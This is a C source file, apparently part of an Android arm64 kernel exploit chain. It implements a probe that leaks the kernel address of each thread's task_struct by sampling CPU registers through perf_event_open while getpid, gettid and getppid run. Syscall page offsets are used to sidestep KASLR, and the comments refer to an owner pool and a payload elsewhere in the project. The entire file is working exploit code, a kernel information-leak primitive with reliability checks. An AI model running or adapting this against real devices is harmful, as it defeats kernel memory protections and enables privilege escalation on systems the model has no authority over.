// Task leak probe: IP-conditioned extraction, three independent windows.
//
// WHY
// ---
// The shipping owner pool already spawns one thread per slot and calls
// perf_find_task() inside it, i.e. it MEANS to obtain each thread's own
// task_struct.  The defect is the extraction: perf_find_task() (main.c:1806)
// throws the sample IP away (`p += 8; /* skip IP */`), ORs all 32 general
// registers into a candidate list and votes.  Voting can return a kernel static
// or a stranger's task, which is why the pool needs a dedup pass, an init_task
// fallback and a "pool gave the wrong task" workaround.
//
// arm64 keeps `current` in SP_EL0 while in kernel mode, and the cheap syscalls
// move it into a register early:
//
//   __arm64_sys_getpid   +0x14  mrs  x0,  SP_EL0     x0  = current
//   __arm64_sys_gettid   +0x14  mrs  x0,  SP_EL0     x0  = current
//   __arm64_sys_getppid  +0x18  mrs  x19, SP_EL0     x19 = current
//
// None of the three crosses a page, so `ip & 0xfff` identifies them without
// knowing the KASLR slide.  A sample inside a window carries `current` in the
// register that window names.
//
// WHY THREE WINDOWS
// -----------------
// One window can be hit by an unrelated function that happens to share the page
// offset -- one run of this probe looked clean (511/512) and the next did not.
// Three windows, three pages, two different registers, agreeing on one value is
// evidence; "the value is far from init_task" is not (that distance is a
// heuristic from the payload, not a law).
//
// CRITERIA (written before the run; the probe prints them itself)
//   A. each window yields its modal value with >=90% of its own hits, on every
//      thread (majority, not "the last one sampled").
//   B. the three windows agree with each other.
//   C. different threads give DIFFERENT values, otherwise we are reading
//      something thread-independent.
//   D. the value is 8-byte aligned and outside the kernel image's linear alias
//      [0xffffff8002000000, 0xffffff8004800000) -- a sanity bound only.
//
// Build: aarch64-linux-android35-clang (Bionic rejects -android21's PT_TLS
// alignment).  Static, runs from /data/local/tmp, writes nothing.

#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/perf_event.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>
#include <sys/wait.h>

#ifndef __NR_perf_event_open
#define __NR_perf_event_open 241
#endif

#define NPAGES 33
#define DATASZ (4096 * 32)
#define MAXSAMPLES 20000
#define MAXHITS 2048

/* sample_regs_intr: x0 (bit 0) and x19 (bit 19) -> two values per record. */
#define G_MASK ((1ULL << 0) | (1ULL << 19))
#define G_NREGS 2

struct sample {
    uint64_t ip;
    uint64_t reg[G_NREGS];
};

struct win {
    unsigned lo, hi;   /* ip & 0xfff range: [lo, hi) */
    int reg;           /* which sampled register holds current there */
    const char *name;
};

static const struct win WINS[3] = {
    {0xef0, 0xf40, 0, "getpid/x0"},
    {0x400, 0x42c, 0, "gettid/x0"},
    {0xdd8, 0xe4c, 1, "getppid/x19"},
};

/* Kernel image inside the linear alias (phys 0x02000000..0x04800000).
 * Sanity bound only: a task_struct does NOT have to live far from init_task. */
#define IMG_LO 0xffffff8002000000ULL
#define IMG_HI 0xffffff8004800000ULL

struct wres {
    int hits;
    int distinct;
    uint64_t modal;
    int modal_cnt;
};

struct result {
    int samples;
    struct wres w[3];
    uint64_t value;
    int agree;
};

static int parse_samples(void *buf, struct sample *out, int maxout)
{
    struct perf_event_mmap_page *hdr = buf;
    uint64_t head = hdr->data_head;
    __sync_synchronize();
    char *base = (char *)buf + 4096;
    uint64_t pos = hdr->data_tail;
    int n = 0;

    while (pos < head && n < maxout) {
        if (pos + sizeof(struct perf_event_header) > head)
            break;
        struct perf_event_header *ev = (void *)(base + (pos % DATASZ));
        if (ev->size == 0 || pos + ev->size > head)
            break;
        if (ev->type == PERF_RECORD_SAMPLE) {
            char *p = (char *)ev + sizeof(*ev);
            out[n].ip = *(uint64_t *)p;
            p += 8;
            uint64_t abi = *(uint64_t *)p;
            p += 8;
            /* MEASURED LAYOUT: hdr(8) + ip(8) + abi(8) + selected regs.
             * There is NO `nr` field on this kernel (a two-register record is
             * 40 bytes).  Inserting a skip here makes reg[0] the next record's
             * header, 0x0020000100000009. */
            if (abi == 1 || abi == 2) {
                for (int i = 0; i < G_NREGS; i++)
                    out[n].reg[i] = ((uint64_t *)p)[i];
            } else {
                out[n].reg[0] = 0;
                out[n].reg[1] = 0;
            }
            n++;
        }
        pos += ev->size;
    }
    hdr->data_tail = head;
    return n;
}

static void score_window(const struct sample *s, int n, const struct win *w,
                         struct wres *r)
{
    uint64_t vals[MAXHITS];
    int hits = 0;

    memset(r, 0, sizeof(*r));
    for (int i = 0; i < n; i++) {
        unsigned lo = (unsigned)(s[i].ip & 0xfffULL);
        if (lo < w->lo || lo >= w->hi)
            continue;
        uint64_t v = s[i].reg[w->reg] | (0x0fULL << 56);
        if (v < 0xffffff8000000000ULL || v >= 0xffffff8100000000ULL)
            continue;                    /* not a linear-map pointer */
        if (hits < MAXHITS)
            vals[hits++] = v;
    }
    for (int i = 0; i < hits; i++) {
        int c = 0;
        for (int j = 0; j < hits; j++)
            if (vals[j] == vals[i])
                c++;
        if (c > r->modal_cnt) {
            r->modal_cnt = c;
            r->modal = vals[i];
        }
    }
    for (int i = 0; i < hits; i++) {
        int seen = 0;
        for (int j = 0; j < i; j++)
            if (vals[j] == vals[i]) {
                seen = 1;
                break;
            }
        if (!seen)
            r->distinct++;
    }
    r->hits = hits;
}

static void *leaker(void *arg)
{
    struct result *r = arg;
    struct perf_event_attr pe;

    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 500;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = G_MASK;
    pe.disabled = 1;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.exclude_idle = 1;

    printf("  [l] opening perf (tid=%d)\n", (int)syscall(__NR_gettid));
    int fd = (int)syscall(__NR_perf_event_open, &pe, 0, -1, -1, 0);
    if (fd < 0) {
        fprintf(stderr, "perf_event_open errno=%d\n", errno);
        return NULL;
    }
    size_t msz = 4096 * NPAGES;
    void *buf = mmap(NULL, msz, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (buf == MAP_FAILED) {
        fprintf(stderr, "perf mmap errno=%d\n", errno);
        close(fd);
        return NULL;
    }

    struct sample *s = calloc(MAXSAMPLES, sizeof(*s));
    printf("  [l] calloc=%p (%zu bytes) buf=%p\n", (void *)s,
           (size_t)MAXSAMPLES * sizeof(*s), buf);
    if (!s) {
        fprintf(stderr, "calloc failed\n");
        munmap(buf, msz);
        close(fd);
        return NULL;
    }
    int n = 0;
    for (int round = 0; round < 40 && n < MAXSAMPLES; round++) {
        ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
        for (volatile int i = 0; i < 50000; i++) {
            switch (i & 3) {
            case 0:
            case 3:
                syscall(__NR_getpid);
                break;
            case 1:
                syscall(__NR_gettid);
                break;
            default:
                syscall(__NR_getppid);
                break;
            }
        }
        ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
        n += parse_samples(buf, s + n, MAXSAMPLES - n);
    }
    r->samples = n;
    printf("  [l] collected n=%d\n", n);

    for (int i = 0; i < 3; i++)
        score_window(s, n, &WINS[i], &r->w[i]);

    printf("  [l] scored\n");
    r->agree = 0;
    if (r->w[0].modal && r->w[0].modal == r->w[1].modal &&
        r->w[0].modal == r->w[2].modal &&
        r->w[0].modal_cnt * 10 >= r->w[0].hits * 9 &&
        r->w[1].modal_cnt * 10 >= r->w[1].hits * 9 &&
        r->w[2].modal_cnt * 10 >= r->w[2].hits * 9) {
        r->agree = 1;
        r->value = r->w[0].modal;
    }

    free(s);
    munmap(buf, msz);
    close(fd);
    return NULL;
}

static void report(const char *name, const struct result *r)
{
    printf("%-9s samples=%-6d ", name, r->samples);
    for (int i = 0; i < 3; i++)
        printf("%s=%016llx(%d/%d,%dd) ", WINS[i].name,
               (unsigned long long)r->w[i].modal, r->w[i].modal_cnt,
               r->w[i].hits, r->w[i].distinct);
    printf("=> %016llx %s\n", (unsigned long long)r->value,
           r->agree ? "AGREE" : "NO-AGREE");
}

/* Run one measurement in a forked child.  A child has its own task_struct, so
 * criterion C is still meaningful, and it sidesteps the pthread path that
 * segfaulted on this static-bionic probe (unresolved; recorded in the doc). */
static int run_child(struct result *out)
{
    struct result *sh = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                             MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (sh == MAP_FAILED)
        return -1;
    memset(sh, 0, sizeof(*sh));
    pid_t p = fork();
    if (p < 0) {
        munmap(sh, 4096);
        return -1;
    }
    if (p == 0) {
        leaker(sh);
        _exit(0);
    }
    int st = 0;
    waitpid(p, &st, 0);
    *out = *sh;
    munmap(sh, 4096);
    return 0;
}

static void *thread_entry(void *arg)
{
    struct result *r = arg;
    leaker(r);
    return NULL;
}

/* bionic's default pthread stack is 1 MB; score_window keeps a 16 KB array on
 * the stack and leaker another few KB, but be explicit rather than rely on it. */
static pthread_attr_t g_attr;
static void make_attr(void)
{
    pthread_attr_init(&g_attr);
    pthread_attr_setstacksize(&g_attr, 4u << 20);
}

int main(void)
{
    struct result a, b, c;
    pthread_t th;

    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[tp] getpid x0 [0xef0,0xf40) | gettid x0 [0x400,0x42c) | "
           "getppid x19 [0xdd8,0xe4c)\n");

    make_attr();
    memset(&a, 0, sizeof(a));
    leaker(&a);
    report("main", &a);

    memset(&b, 0, sizeof(b));
    run_child(&b);
    report("child-2", &b);

    memset(&c, 0, sizeof(c));
    run_child(&c);
    report("child-3", &c);

    int A = a.agree && b.agree && c.agree;
    int B = A;
    int C = a.value && b.value && c.value && a.value != b.value &&
            b.value != c.value;
    uint64_t v = a.value;
    int D = v && (v & 7) == 0 && !(v >= IMG_LO && v < IMG_HI);

    printf("\n[verdict] A(each window majority, every thread): %s\n",
           A ? "PASS" : "FAIL");
    printf("[verdict] B(three windows agree)               : %s\n",
           B ? "PASS" : "FAIL");
    printf("[verdict] C(threads => distinct tasks)         : %s\n",
           C ? "PASS" : "FAIL");
    printf("[verdict] D(aligned, outside kernel image)     : %s\n",
           D ? "PASS" : "FAIL");
    return (A && B && C && D) ? 0 : 1;
}
